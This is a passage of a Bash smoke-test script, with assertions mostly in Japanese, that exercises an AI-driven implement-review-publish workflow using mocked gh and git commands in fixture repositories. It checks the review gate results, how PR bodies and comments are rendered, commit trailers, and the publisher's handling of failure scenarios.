    review_test_line="$(grep -nF 'test/changed.test.js' "$review_comment" | head -n1 | cut -d: -f1)"
    review_config_line="$(grep -nF 'package.json' "$review_comment" | head -n1 | cut -d: -f1)"
    review_log_line="$(grep -nF '/actions/runs/987654' "$review_comment" | head -n1 | cut -d: -f1)"
    if [[ "$review_note_line" -lt "$review_check_line" &&
          "$review_check_line" -lt "$review_skip_line" &&
          "$review_skip_line" -lt "$review_test_line" &&
          "$review_test_line" -lt "$review_config_line" &&
          "$review_config_line" -lt "$review_log_line" ]]; then
      pass "render_review_comment は確認事項・checks・省略・レビュー・テスト・設定・ログの順に出力する"
    else
      fail "render_review_comment は確認事項・checks・省略・レビュー・テスト・設定・ログの順に出力する"
    fi
  else
    fail "render_review_comment の各分岐を出力する"
  fi

  rereview_root="$tmpdir/render-rereview"
  rereview_comment="$tmpdir/render-rereview-comment.md"
  rereview_gates="$tmpdir/render-rereview-gates.md"
  mkdir -p "$rereview_root/.agent-run"
  run_dir="$rereview_root/.agent-run"
  printf 'Initial `Claude` finding.\n' >"$run_dir/claude-review.md"
  printf 'Verdict: PASS\n\nResolved.\n' >"$run_dir/claude-rereview.md"
  printf 'Initial Codex finding.\n' >"$run_dir/codex-review.md"
  printf 'Verdict: FAIL\n\n`Regression` remains.\n' >"$run_dir/codex-rereview.md"
  printf 'discarded\tchecks `failed` after /simplify\n' >"$run_dir/simplify-status.tsv"
  printf 'claude-review\tpass\tREREVIEW-PASS\t-\n' >"$run_dir/gate-results.tsv"
  printf 'codex-review\tfindings\tREREVIEW-FAIL\tRegression remains\n' >>"$run_dir/gate-results.tsv"
  if render_review_comment_in_tmpdir "$review_notes" 0 "" "" "" "" "$run_dir" "$rereview_comment" &&
     render_gate_results_section >"$rereview_gates" &&
     grep -Fq '`claude-review`: 初回の指摘 `Initial Claude finding.` → 再レビュー PASS' "$rereview_comment" &&
     grep -Fq '`codex-review`: 初回の指摘 `Initial Codex finding.` → 再レビュー FAIL: `Regression remains.`' "$rereview_comment" &&
     grep -Fq '/simplify による整理:' "$rereview_comment" &&
     grep -Fq '破棄（理由: `checks failed after /simplify`）' "$rereview_comment" &&
     grep -Fq 'claude-review: PASS（再レビュー後）' "$rereview_gates" &&
     grep -Fq 'codex-review: 指摘あり・要確認（再レビュー後）' "$rereview_gates"; then
    pass "publisher は再レビューと /simplify の結果を安全なラベルで表示する"
  else
    fail "publisher は再レビューと /simplify の結果を安全なラベルで表示する"
  fi

  printf 'Re-review not run.\n' >"$run_dir/claude-rereview.md"
  printf 'Re-review skipped: deadline does not allow the re-review\n' >"$run_dir/codex-rereview.md"
  printf 'skipped\tpermission preflight inconclusive\n' >"$run_dir/simplify-status.tsv"
  if render_review_comment_in_tmpdir "$review_notes" 0 "" "" "" "" "$run_dir" "$rereview_comment" &&
     ! grep -Fq 'Re-review not run.' "$rereview_comment" &&
     grep -Fq '`codex-review`: 初回の指摘 `Initial Codex finding.` → 再レビュー skip' "$rereview_comment" &&
     grep -Fq '未実行（理由: `permission preflight inconclusive`）' "$rereview_comment"; then
    pass "publisher は未実行の再レビューを表示せず skip と /simplify 未実行を記録する"
  else
    fail "publisher は未実行の再レビューを表示せず skip と /simplify 未実行を記録する"
  fi

  fix_root="$tmpdir/publish-with-fix"
  fix_body="$tmpdir/pr-with-fix.md"
  write_publish_fixture "$fix_root" true
  run_dir="$fix_root/.agent-run"
  if render_pr_body "$fix_body" "$tmpdir/pr-with-fix-notes.md" &&
     ! grep -Eq 'Implementation Review|Trusted checks|Fixture implementation plan|Fixture fix' "$fix_body"; then
    pass "修正ラウンドの成果物をPR本文へ転記しない"
  else
    fail "修正ラウンドの成果物をPR本文へ転記しない"
  fi

  if [[ "$(format_pr_title feat 'Issue タイトル' 4242)" == 'feat: Issue タイトル (#4242)' ]]; then
    pass "PRタイトルをIssueタイトルと番号から生成する"
  else
    fail "PRタイトルをIssueタイトルと番号から生成する"
  fi

  title_repo="$tmpdir/render-pr-title-repo"
  title_output="$tmpdir/render-pr-title.txt"
  if init_fixture_repo "$title_repo" &&
     fixture_git -C "$title_repo" -c user.name=smoke -c user.email=smoke@example.invalid commit --allow-empty -qm 'Initial commit'; then
    TRUSTED_DEFAULT_SHA="$(fixture_git -C "$title_repo" rev-parse HEAD)"
    gh() { [[ "$1 $2" == 'api '* ]] && printf 'Fixture issue\n'; }
    if run_in_fixture_repo "$title_repo" render_pr_title "$title_output" &&
       [[ "$(<"$title_output")" == 'feat: Fixture issue (#4242)' ]] &&
       fixture_git -C "$title_repo" -c user.name=smoke -c user.email=smoke@example.invalid commit --allow-empty -qm 'fix(scope): 🐛 x' &&
       run_in_fixture_repo "$title_repo" render_pr_title "$title_output" &&
       [[ "$(<"$title_output")" == 'fix(scope): 🐛 x' ]] &&
       fixture_git -C "$title_repo" -c user.name=smoke -c user.email=smoke@example.invalid commit --allow-empty -qm 'chore: 🔧 rerun follow-up' &&
       run_in_fixture_repo "$title_repo" render_pr_title "$title_output" &&
       [[ "$(<"$title_output")" == 'feat: Fixture issue (#4242)' ]]; then
      pass "render_pr_title は単一コミットならその件名を、再実行で複数コミットに増えた場合や未コミットならIssueタイトルへフォールバックする"
    else
      fail "render_pr_title は単一コミットならその件名を、再実行で複数コミットに増えた場合や未コミットならIssueタイトルへフォールバックする"
    fi
  else
    fail "render_pr_title 検証用の fixture リポジトリを作成できない"
  fi

  fallback_root="$tmpdir/publish-fallback"
  fallback_body="$tmpdir/pr-fallback.md"
  fallback_notes="$tmpdir/pr-fallback-notes.md"
  fallback_comment="$tmpdir/pr-fallback-comment.md"
  mkdir -p "$fallback_root/.agent-run"
  run_dir="$fallback_root/.agent-run"
  if render_pr_body "$fallback_body" "$fallback_notes" &&
     render_review_comment_in_tmpdir "$fallback_notes" 0 "" "" "" "" "" "$fallback_comment" &&
     grep -Fq '## 概要' "$fallback_body" &&
     grep -Fq 'Closes #4242' "$fallback_body" &&
     grep -Fq '@hiroya232 要確認項目:  ' "$fallback_comment" &&
     grep -Fq -- '- 差分の人間によるレビュー' "$fallback_comment"; then
    pass "Claude本文が無い場合は安全な本文とコメントへフォールバックする"
  else
    fail "Claude本文が無い場合は安全な本文とコメントへフォールバックする"
  fi

  missing_overview_root="$tmpdir/publish-missing-overview"
  missing_overview_body="$tmpdir/pr-missing-overview.md"
  missing_overview_notes="$tmpdir/pr-missing-overview-notes.md"
  missing_overview_comment="$tmpdir/pr-missing-overview-comment.md"
  mkdir -p "$missing_overview_root/.agent-run"
  printf '%s\n' \
    '## 変更内容' \
    '' \
    '概要がありません。' \
    '' \
    '## 要確認項目' \
    '' \
    '- 元の要確認項目です。' >"$missing_overview_root/.agent-run/pr-body.md"
  run_dir="$missing_overview_root/.agent-run"
  if render_pr_body "$missing_overview_body" "$missing_overview_notes" &&
     render_review_comment_in_tmpdir "$missing_overview_notes" 0 "" "" "" "" "" "$missing_overview_comment" &&
     grep -Fq '## 概要' "$missing_overview_body" &&
     ! grep -Fq '## 要確認項目' "$missing_overview_body" &&
     grep -Fq -- '- 元の要確認項目です。' "$missing_overview_comment"; then
    pass "概要がないClaude本文は安全な本文と元の要確認項目を保持する"
  else
    fail "概要がないClaude本文は安全な本文と元の要確認項目を保持する"
  fi

  for fence_marker in '````' '~~~~'; do
    fence_input="$tmpdir/pr-fence-${fence_marker:0:1}.md"
    fence_body="$tmpdir/pr-fence-${fence_marker:0:1}-body.md"
    fence_notes="$tmpdir/pr-fence-${fence_marker:0:1}-notes.md"
    {
      printf '## 概要\n\n%s\n' "$fence_marker"
      printf '  %snot-a-closing-fence\n' "$fence_marker"
      head -c 21000 </dev/zero | tr '\0' x
      printf '\n%s\n\n## 要確認項目\n\n- 手動確認が必要です。\n' "$fence_marker"
    } >"$fence_input"
    if compose_agent_body "$fence_input" "$fence_body" "$fence_notes" &&
       grep -Fq "$fence_marker"$'\n\n[Output truncated; full output remains in workflow artifacts.]' "$fence_body" &&
       awk -v marker="$fence_marker" '
         $0 == marker { fenced = !fenced; next }
         $0 == "[Output truncated; full output remains in workflow artifacts.]" {
           notice_found = 1
           notice_outside_fence = !fenced
         }
         END { exit !(notice_found && notice_outside_fence) }
       ' "$fence_body" &&
       grep -Fq -- '- 手動確認が必要です。' "$fence_notes"; then
      pass "${fence_marker} の非空白接尾辞を閉じfenceと誤認せず、noticeをfence外に置く"
    else
      fail "${fence_marker} の非空白接尾辞を閉じfenceと誤認せず、noticeをfence外に置く"
    fi
  done
fi

# Execute the runner's actual checks/review functions with deterministic external tools.
for gate_scenario in pass checks-fail claude-fail codex-fail claude-command codex-command claude-empty-findings invalid-output deadline modified-state; do
  gate_fixture="$tmpdir/gates-$gate_scenario"
  mkdir -p "$gate_fixture"
  (
    set -euo pipefail
    run_dir="$gate_fixture"
    fix_attempts=3
    claude_timeout=1
    codex_timeout=1
    phase=fixture
    begin_phase() { phase="$1"; }
    git() { [[ "$1" != rev-parse ]] || printf 'fixture-head\n'; }
    render_prompt() { :; }
    render_checks_md() { :; }
    refresh_implementation_diff() { printf 'diff\n' >"$run_dir/implementation.diff"; }
    run_logged() { [[ "$gate_scenario" != checks-fail ]] || return 7; }
    record_skip() { :; }
    deadline_allows() { [[ "$gate_scenario" != deadline ]]; }
    snapshot_review_state() { :; }
    review_state_changed() { [[ "$gate_scenario" == modified-state ]]; }
    restore_review_state() { :; }
    run_checks_with_fixes() { :; }
    run_reviewer() {
      printf '%s\n' "$1" >>"$run_dir/phases"
      [[ "$gate_scenario" != "$1-command" ]] || return 42
      if [[ "$gate_scenario" == invalid-output ]]; then
        printf 'invalid\n' >"$5"
      elif [[ "$gate_scenario" == "$1-fail" ]]; then
        printf '{"verdict":"FAIL","findings":"fixture finding"}\n' >"$5"
      elif [[ "$gate_scenario" == "$1-empty-findings" ]]; then
        printf '{"verdict":"FAIL","findings":"   "}\n' >"$5"
      else
        printf '{"verdict":"PASS","findings":"clear"}\n' >"$5"
      fi
    }
    eval "$(sed -n '/^collect_checks_and_diff() {$/,/^}$/p; /^write_checks_status() {$/,/^}$/p' "$agent_implement_source")"
    eval "$run_review_definition"
    collect_checks_and_diff
    run_review claude
    run_review codex
    printf 'pr-body\n' >>"$run_dir/phases"
    write_gate_summary
    [[ "$gate_failed" == false ]]
  ) >"$gate_fixture/output" 2>&1
  gate_status=$?
  expected_status=1
  case "$gate_scenario" in pass|deadline|modified-state|claude-fail|codex-fail) expected_status=0 ;; esac
  if [[ "$gate_status" -eq "$expected_status" ]] &&
     grep -Fxq pr-body "$gate_fixture/phases" &&
     [[ "$(wc -l <"$gate_fixture/gate-results.tsv")" -eq 3 ]] &&
     { [[ "$gate_scenario" == deadline ]] ||
       { grep -Fxq claude "$gate_fixture/phases" && grep -Fxq codex "$gate_fixture/phases"; }; } &&
     { [[ "$gate_scenario" != claude-fail ]] || grep -Fq $'claude-review\tfindings\t' "$gate_fixture/gate-results.tsv"; } &&
     { [[ "$gate_scenario" != codex-fail ]] || grep -Fq $'codex-review\tfindings\t' "$gate_fixture/gate-results.tsv"; } &&
     { [[ "$gate_scenario" != claude-empty-findings ]] || grep -Fq $'claude-review\tfail\t' "$gate_fixture/gate-results.tsv"; }; then
    pass "runner gate fixture: $gate_scenario は後続レビュー・本文生成を完了して正しい終了コードを返す"
  else
    fail "runner gate fixture: $gate_scenario"
    cat "$gate_fixture/output" >&2
  fi
done

run_dir="$tmpdir/gate-normalization"
mkdir -p "$run_dir"
record_gate_result checks fail 1 $'multiline\nreason\twith tabs'
record_gate_result checks pass 0 -
write_gate_summary
if [[ "$gate_failed" == false && "$(wc -l <"$run_dir/gate-results.tsv")" -eq 1 ]]; then
  pass "再実行で成功した checks は最終結果を採用する"
else
  fail "再実行で成功した checks は最終結果を採用する"
fi

# Run the complete publisher against isolated Git fixtures; GitHub and push are mocked.
run_publisher_fixture() {
  export ISSUE_NUMBER=4242 GITHUB_REPOSITORY=fixture/repo GH_TOKEN=fixture-token
  export DEFAULT_BRANCH=main AGENT_MENTION_USER=fixture GITHUB_RUN_ID=123
  export RUNNER_TEMP="$publisher_fixture/temp" SMOKE_PUBLISH_SCENARIO="$publish_scenario"
  export SMOKE_PUBLISH_LOG="$publisher_fixture/calls" AGENT_RESULT=failure
  export TRUSTED_DEFAULT_SHA="$publisher_fixture_base"
  export GITHUB_OUTPUT="$publisher_fixture/temp/github-output"
  mkdir -p "$RUNNER_TEMP" .agent-run .git/info
  : >"$GITHUB_OUTPUT"
  printf '.agent-run/\ntemp/\ncalls\n' >>.git/info/exclude
  # aidd-template 自身では post-create.sh が APM 展開物を .git/info/exclude
  # で無視させる。無視済みの追跡済みファイルの変更・未追跡ファイルが publisher
  # の commit に混入しないことを、後段の assert_publisher_excludes_apm_changes
  # で全シナリオ共通に検証する。
  printf '/.agents/\n/.claude/\n/.codex/\n/.mcp.json\n' >>.git/info/exclude
  printf '{"base":false}\n' >.claude/settings.json
  printf 'untracked\n' >.claude/local.json
  printf 'implementation\n' >source.txt
  printf 'fixture diff\n' >.agent-run/implementation.diff
  cp "$tmpdir/gates-checks-fail/gate-summary.txt" .agent-run/gate-summary.txt
  case "$publish_scenario" in
    success|success-existing|success-stale-trailer|success-legacy-trailer|success-legacy-body|later-failure|remove-label-error)
      cp "$tmpdir/gates-pass/gate-summary.txt" .agent-run/gate-summary.txt
      [[ "$publish_scenario" == later-failure ]] || AGENT_RESULT=success ;;
    closing-keywords)
      printf '%s\n' \
        'gate_failed=true' \
        $'checks\tpass\t0\t-' \
        $'claude-review\tfail\tcommand-failed\tCloses #999 and Fixes fixture/repo#100' \
        $'codex-review\tpass\t0\t-' >.agent-run/gate-summary.txt ;;
    claude-fail|codex-fail|claude-command|codex-command)
      cp "$tmpdir/gates-$publish_scenario/gate-summary.txt" .agent-run/gate-summary.txt
      # findings ゲートを要確認項目コメントへ載せる検証のため、レビュー本文の実体も揃える。
      for review_name in claude-review codex-review; do
        [[ -f "$tmpdir/gates-$publish_scenario/$review_name.md" ]] &&
          cp "$tmpdir/gates-$publish_scenario/$review_name.md" ".agent-run/$review_name.md"
      done ;;
    unknown) rm .agent-run/gate-summary.txt; AGENT_RESULT=success ;;
    no-diff) rm .agent-run/implementation.diff; unset TRUSTED_DEFAULT_SHA ;;
    stopped)
      rm .agent-run/implementation.diff
      unset TRUSTED_DEFAULT_SHA
      # stop_run は exit 0 するため、実際のワークフローでは run-agent ステップの
      # outcome（AGENT_RESULT）は success になる。
      AGENT_RESULT=success
      printf 'The automated implementation stopped during **Codex implementation** without publishing.\n\nCodex implementation failed (exit 1); no pull request was created.\n' >.agent-run/stopped.md
      ;;
  esac
  if [[ "$publish_scenario" == committed || "$publish_scenario" == success-existing || "$publish_scenario" == success-stale-trailer || "$publish_scenario" == success-legacy-trailer || "$publish_scenario" == success-legacy-body ]]; then
    command git add source.txt
    if [[ "$publish_scenario" == success-stale-trailer ]]; then
      command git -c 'user.name=agent-implement[bot]' -c 'user.email=agent-implement[bot]@users.noreply.github.com' commit -qm "$(printf 'feat: original\n\nOriginal rationale.\n\n<!-- agent-implement:gate-failure-trailer -->\n失敗理由:\n- checks: old failure (7)\n\nログ: https://github.com/fixture/repo/actions/runs/456\n\n%s\n' "$claude_commit_trailers")"
    elif [[ "$publish_scenario" == success-legacy-trailer ]]; then
      command git -c user.name=fixture -c user.email=fixture@example.invalid commit -qm $'feat: original\n\nOriginal rationale.\n\n失敗理由:\n- checks: old failure (7)\n\nログ: https://github.com/fixture/repo/actions/runs/456\n'
    elif [[ "$publish_scenario" == success-legacy-body ]]; then
      command git -c user.name=fixture -c user.email=fixture@example.invalid commit -qm $'feat: original\n\nOriginal rationale.\n\n```text\n失敗理由:\n- checks: old failure (7)\n\nログ: https://github.com/fixture/repo/actions/runs/456\n```\n'
    elif [[ "$publish_scenario" == committed ]]; then
      command git -c user.name="$human_name" -c user.email="$human_email" commit -qm "$(printf 'feat: original\n\nOriginal rationale.\n\n%s\n' "$claude_commit_trailers")"
    else
      command git -c user.name=fixture -c user.email=fixture@example.invalid commit -qm $'feat: original\n\nOriginal rationale.'
    fi
  fi
  gh() {
    printf '%s\n' "$*" >>"$SMOKE_PUBLISH_LOG"
    case "$1 $2" in
      'api '*) printf 'Fixture issue\n' ;;
      'pr list')
        if [[ " $* " == *' --state merged '* ]]; then
          # commit-and-push.sh のpush前マージ済みガード。既存PR一覧とは別クエリ。
          case "$SMOKE_PUBLISH_SCENARIO" in
            merged) printf '42\n' ;;
          esac
        else
          case "$SMOKE_PUBLISH_SCENARIO" in
            existing|existing-unsupported|permission|label-error) printf '42\tOPEN\tfalse\n' ;;
            existing-draft-labeled|success-existing|success-stale-trailer|success-legacy-trailer|success-legacy-body) printf '42\tOPEN\ttrue\n' ;;
            merged|merged-after-push) printf '[{"number":42,"state":"MERGED","isDraft":false}]\n' | jq -r "${!#}" ;;
            closed) printf '[{"number":41,"state":"CLOSED","isDraft":false}]\n' | jq -r "${!#}" ;;
          esac
        fi ;;
      'pr create'|'pr ready')
        if [[ " $* " == *' --draft '* || " $* " == *' --undo '* ]]; then
          case "$SMOKE_PUBLISH_SCENARIO" in
            unsupported|existing-unsupported|label-error)
              printf 'Draft pull requests are not supported for private repositories on your current GitHub plan.\n' >&2
              return 1 ;;
            permission) printf 'HTTP 403 permission denied\n' >&2; return 1 ;;
          esac
        fi
        [[ "$2" != create ]] || printf 'https://github.com/fixture/repo/pull/42\n' ;;
      'pr edit')
        if [[ "$SMOKE_PUBLISH_SCENARIO" == remove-label-error && " $* " == *' --remove-label '* ]]; then return 1; fi
        if [[ "$SMOKE_PUBLISH_SCENARIO" == label-error && " $* " == *' --add-label '* ]]; then return 1; fi ;;
    esac
    return 0
  }
  git() {
    if [[ " $* " == *' push '* ]]; then
      if [[ "$SMOKE_PUBLISH_SCENARIO" == push-failure ]]; then
        return 1
      fi
      printf 'git push\n' >>"$SMOKE_PUBLISH_LOG"
      return 0
    fi
    command git "$@"
  }
  export -f gh git
  # ワークフロー側は両ステップとも if: always() のため、pushが失敗しても
  # publish側は必ず実行される。
  bash "$commit_push_source"
  export AGENT_PUSHED="$(awk -F= '$1 == "pushed" { v = $2 } END { print v }' "$GITHUB_OUTPUT")"
  bash "$publish_source"
}

# stage_implementation_changes 相当の除外が publisher からも欠けていないかを、
# 全シナリオ共通で「無視済みAPM展開物の追跡済み変更・未追跡ファイルがcommitに
# 含まれていないこと」を実際の commit tree から直接検証する。
assert_publisher_excludes_apm_changes() {
  local committed_settings
  committed_settings="$(fixture_git -C "$publisher_fixture" show HEAD:.claude/settings.json 2>/dev/null)" || return 1
  [[ "$committed_settings" == '{"base":true}' ]] &&
    ! fixture_git -C "$publisher_fixture" ls-tree -r HEAD --name-only | grep -Fxq '.claude/local.json'
}

for publish_scenario in new existing closed unsupported existing-unsupported success success-existing success-stale-trailer success-legacy-trailer success-legacy-body existing-draft-labeled later-failure committed unknown no-diff stopped merged merged-after-push push-failure permission label-error remove-label-error closing-keywords claude-fail codex-fail claude-command codex-command; do
  publisher_fixture="$tmpdir/publisher-$publish_scenario"
  init_fixture_repo "$publisher_fixture"
  fixture_git -C "$publisher_fixture" checkout -qb agent/issue-4242
  printf 'base\n' >"$publisher_fixture/source.txt"
  mkdir -p "$publisher_fixture/.claude"
  printf '{"base":true}\n' >"$publisher_fixture/.claude/settings.json"
  fixture_git -C "$publisher_fixture" add source.txt .claude/settings.json
  fixture_git -C "$publisher_fixture" -c user.name=fixture -c user.email=fixture@example.invalid commit -qm 'chore: base'
  publisher_fixture_base="$(fixture_git -C "$publisher_fixture" rev-parse HEAD)"
  run_in_fixture_repo "$publisher_fixture" run_publisher_fixture >"$tmpdir/publisher-$publish_scenario-output" 2>&1
  publish_status=$?
  publish_ok=true
  case "$publish_scenario" in
    no-diff|merged)
      [[ "$publish_status" == 0 ]] &&
        grep -q '^issue comment ' "$publisher_fixture/calls" &&
        ! grep -Eq '^(git push|pr create|pr comment)' "$publisher_fixture/calls" || publish_ok=false ;;
    stopped)
      # stopped.md が失敗判定より優先され、正確な停止理由がコメントに載ることを確認する。
      [[ "$publish_status" == 0 ]] &&
        grep -q '^issue comment ' "$publisher_fixture/calls" &&
        ! grep -Eq '^(git push|pr create|pr comment)' "$publisher_fixture/calls" &&
        [[ -f "$publisher_fixture/temp/agent-comment.md" ]] &&
        head -n1 "$publisher_fixture/temp/agent-comment.md" | grep -q 'ワークフローを停止しました' &&
        grep -Fq 'Codex implementation failed' "$publisher_fixture/temp/agent-comment.md" || publish_ok=false ;;
    push-failure)
      # commit-and-push.sh 側の git push 失敗が push_error() 経由で
      # pushed=false を記録し、publish側がAGENT_PUSHEDを見て通知することを確認する。
      [[ "$publish_status" != 0 ]] &&
        grep -q '^issue comment ' "$publisher_fixture/calls" &&
        ! grep -Eq '^(git push|pr create|pr comment)' "$publisher_fixture/calls" || publish_ok=false ;;
    merged-after-push)
      # push後・publish前にPRがマージされた場合、publish側の後発チェックが
      # PR操作を行わず通知だけで止まることを確認する。
      [[ "$publish_status" == 0 ]] &&
        grep -Fxq 'git push' "$publisher_fixture/calls" &&
        grep -q '^issue comment ' "$publisher_fixture/calls" &&
        ! grep -Eq '^(pr create|pr comment)' "$publisher_fixture/calls" || publish_ok=false ;;
    permission|label-error)
      [[ "$publish_status" != 0 ]] &&
        grep -q '^pr comment 42 ' "$publisher_fixture/calls" &&
        ! grep -q '^issue comment ' "$publisher_fixture/calls" || publish_ok=false ;;
    *)
      expected_status=1
      case "$publish_scenario" in success|success-existing|success-stale-trailer|success-legacy-trailer|success-legacy-body|later-failure|remove-label-error|claude-fail|codex-fail) expected_status=0 ;; esac
      [[ "$publish_status" == "$expected_status" ]] &&
        grep -Fxq 'git push' "$publisher_fixture/calls" &&
        grep -q '^pr comment 42 ' "$publisher_fixture/calls" &&
        ! grep -q '^issue comment ' "$publisher_fixture/calls" &&
        grep -q '^## 実行結果' "$publisher_fixture/temp/agent-pr.md" || publish_ok=false
      if [[ "$publish_scenario" == claude-fail || "$publish_scenario" == codex-fail ]]; then
        grep -Fq 'fixture finding' "$publisher_fixture/temp/agent-pr-comment.md" || publish_ok=false
      fi
      if [[ "$expected_status" == 1 ]]; then
        fixture_git -C "$publisher_fixture" log -1 --format=%B | grep -Fq '<!-- agent-implement:gate-failure-trailer -->' || publish_ok=false
        fixture_git -C "$publisher_fixture" log -1 --format=%B | grep -Fq '失敗理由:' || publish_ok=false
        grep -Fq '失敗理由:' "$publisher_fixture/temp/agent-pr-comment.md" || publish_ok=false
      else
        if [[ "$publish_scenario" == success-legacy-body ]]; then
          fixture_git -C "$publisher_fixture" log -1 --format=%B | grep -Fq '```text' &&
            fixture_git -C "$publisher_fixture" log -1 --format=%B | grep -Fq '失敗理由:' || publish_ok=false
        else
          ! fixture_git -C "$publisher_fixture" log -1 --format=%B | grep -Fq '失敗理由:' || publish_ok=false
        fi
        ! fixture_git -C "$publisher_fixture" log -1 --format=%B | grep -Fq '<!-- agent-implement:gate-failure-trailer -->' || publish_ok=false
        grep -q -- '--remove-label agent:needs-attention' "$publisher_fixture/calls" || publish_ok=false
      fi
      case "$publish_scenario" in
        unsupported|existing-unsupported)
          grep -q '^label create agent:needs-attention ' "$publisher_fixture/calls" &&
            grep -q -- '--add-label agent:needs-attention' "$publisher_fixture/calls" &&
            grep -Fq '通常の PR' "$publisher_fixture/temp/agent-pr-comment.md" || publish_ok=false ;;
        existing) grep -q '^pr ready .*--undo' "$publisher_fixture/calls" || publish_ok=false ;;
        closed)
          grep -q '^pr create .*--draft' "$publisher_fixture/calls" &&
            ! grep -Eq '^pr (reopen|edit 41)' "$publisher_fixture/calls" || publish_ok=false ;;
        success-existing|success-stale-trailer|success-legacy-trailer|success-legacy-body)
          grep -q '^pr ready ' "$publisher_fixture/calls" &&
            ! grep -q -- '--undo' "$publisher_fixture/calls" &&
            fixture_git -C "$publisher_fixture" log -1 --format=%B | grep -Fq 'Original rationale.' || publish_ok=false ;;
        existing-draft-labeled)
          grep -q -- '--remove-label agent:needs-attention' "$publisher_fixture/calls" || publish_ok=false ;;
        closing-keywords)
          commit_message="$(fixture_git -C "$publisher_fixture" log -1 --format=%B)"
          [[ "$commit_message" == *'Closes `#999`'* && "$commit_message" == *'Fixes `fixture/repo#100`'* ]] &&
            ! grep -Eq 'Closes[[:space:]]+#999|Fixes[[:space:]]+fixture/repo#100' <<<"$commit_message" || publish_ok=false ;;
        committed) fixture_git -C "$publisher_fixture" log -1 --format=%B | grep -Fq 'Original rationale.' || publish_ok=false ;;
        success|success-stale-trailer|success-legacy-trailer|success-legacy-body|later-failure|remove-label-error|claude-fail|codex-fail) ! grep -q -- '--draft' "$publisher_fixture/calls" || publish_ok=false ;;
        *) grep -q '^pr create .*--draft' "$publisher_fixture/calls" || publish_ok=false ;;
      esac ;;
  esac
  case "$publish_scenario" in
    no-diff|stopped|merged) ;;
    *)
      [[ "$(fixture_git -C "$publisher_fixture" log -1 --format='%an|%ae|%cn|%ce')" == "$human_identity" ]] || publish_ok=false
      parsed_trailers="$(fixture_git -C "$publisher_fixture" log -1 --format=%B | fixture_git interpret-trailers --parse)"
      grep -Fxq "$codex_trailer" <<<"$parsed_trailers" &&
        grep -Fxq "$generated_trailer" <<<"$parsed_trailers" &&
        ! grep -Eq '失敗理由|ログ:|checks:' <<<"$parsed_trailers" || publish_ok=false
      case "$publish_scenario" in
        committed|success-stale-trailer)
          [[ "$parsed_trailers" == "$claude_commit_trailers" ]] || publish_ok=false ;;
        *)
          ! grep -Fq "$claude_trailer" <<<"$parsed_trailers" &&
            ! grep -Fq 'Closes:' <<<"$parsed_trailers" || publish_ok=false ;;
      esac ;;
  esac
  assert_publisher_excludes_apm_changes || publish_ok=false
  if [[ "$publish_ok" == true ]]; then
    pass "publisher integration fixture: $publish_scenario"
  else
    fail "publisher integration fixture: $publish_scenario (exit $publish_status)"
    cat "$tmpdir/publisher-$publish_scenario-output" >&2
  fi
done

for body_scenario in normal fallback truncated; do
  run_dir="$tmpdir/gate-body-$body_scenario"
  mkdir -p "$run_dir"
  cp "$tmpdir/gates-claude-fail/gate-summary.txt" "$run_dir/gate-summary.txt"
  if [[ "$body_scenario" != fallback ]]; then
    printf '## 概要\n\nFixture body.\n\n## 要確認項目\n\n- Check.\n' >"$run_dir/pr-body.md"
  fi
  if [[ "$body_scenario" == truncated ]]; then
    { printf '## 概要\n\n'; head -c 65000 </dev/zero | tr '\0' x; printf '\n\n## 要確認項目\n\n- Check.\n'; } >"$run_dir/pr-body.md"
  fi
  agent_body_limit=100000
  pr_body_limit=60000
  if render_pr_body "$run_dir/body.md" "$run_dir/notes.md" &&
     [[ "$(wc -c <"$run_dir/body.md")" -le 60000 ]] &&
     grep -Fq 'claude-review: 指摘あり・要確認' "$run_dir/body.md" &&
     grep -Fq 'codex-review: PASS' "$run_dir/body.md" &&
     grep -Fq 'checks: PASS' "$run_dir/body.md" &&
     grep -Fq 'Closes #4242' "$run_dir/body.md" &&
     { [[ "$body_scenario" != truncated ]] || grep -Fq 'Output truncated at 60000 bytes' "$run_dir/body.md"; }; then
    pass "PR本文の $body_scenario 経路はレビュー結果を保持する"
  else
    fail "PR本文の $body_scenario 経路はレビュー結果を保持する"
  fi
done

# モデル非対応は通常のレビュー失敗や修正予算の処理より先に停止する。
if declare -F codex_model_args >/dev/null && declare -F is_codex_model_error >/dev/null; then
  model_settings_ok=true
  model_keys=(
    claude_plan_model claude_plan_effort
    claude_review_model claude_review_effort
    claude_pr_model claude_pr_effort
    codex_plan_review_model codex_plan_review_effort
    codex_implement_model codex_implement_effort
    codex_review_model codex_review_effort
  )
  for model_key in "${model_keys[@]}"; do
    [[ -n "${!model_key}" &&
       "$(grep -c "^${model_key}=" "$agent_implement_source")" -eq 1 ]] || model_settings_ok=false
  done
  if [[ "$model_settings_ok" == true ]]; then
    pass "全工程のモデルと effort は単一定義ブロックの指定値を使う"
  else
    fail "全工程のモデルと effort は単一定義ブロックの指定値を使う"
  fi
  if python3 - "$agent_implement_source" <<'PY'
import re
import sys
from pathlib import Path

source = Path(sys.argv[1]).read_text()
calls = re.findall(r'^\s+(run_claude_(?:readonly|commit) .*)$', source, re.M)
expected = ['review', 'plan', 'plan', 'pr', 'pr']
assert len(calls) == len(expected), calls
for call, role in zip(calls, expected):
    assert f'--model "$claude_{role}_model"' in call, call
    assert f'--effort "$claude_{role}_effort"' in call, call
for value in set(re.findall(r'^(?:claude|codex)_\w+_model="([^"]+)"$', source, re.M)):
    for line in source.splitlines():
        if value in line:
            assert re.match(r'^(claude|codex)_\w+_model=', line), line
PY
  then
    pass "Claude全5工程は対応するモデル・effort変数を渡しモデル名を定義外に直書きしない"
  else
    fail "Claude全5工程は対応するモデル・effort変数を渡しモデル名を定義外に直書きしない"
  fi
  # CLI はスタブなので、工程ごとに異なるテスト値で変数の取り違えも検出する。
  for model_key in "${model_keys[@]}"; do
    printf -v "$model_key" 'fixture-%s' "$model_key"
  done
  (
    run_dir="$tmpdir/claude-model-argv"
    mkdir -p "$run_dir"
    printf 'prompt\n' >"$run_dir/prompt"
    printf '{}\n' >"$run_dir/schema"
    run_claude_readonly() {
      printf '%s\n' "$@" >"$run_dir/argv"
      printf '{"structured_output":{"verdict":"PASS","findings":"clear"}}\n'
    }
    run_logged() {
      local out="$1" err="$2"
      shift 2
      "$@" >"$out" 2>"$err"
    }
    eval "$run_reviewer_definition"
    run_reviewer claude "$run_dir/prompt" "$run_dir/schema" "$run_dir/raw" "$run_dir/result"
  )
  if grep -Fxq -- '--model' "$tmpdir/claude-model-argv/argv" &&
     grep -Fxq "$claude_review_model" "$tmpdir/claude-model-argv/argv" &&
     grep -Fxq -- '--effort' "$tmpdir/claude-model-argv/argv" &&
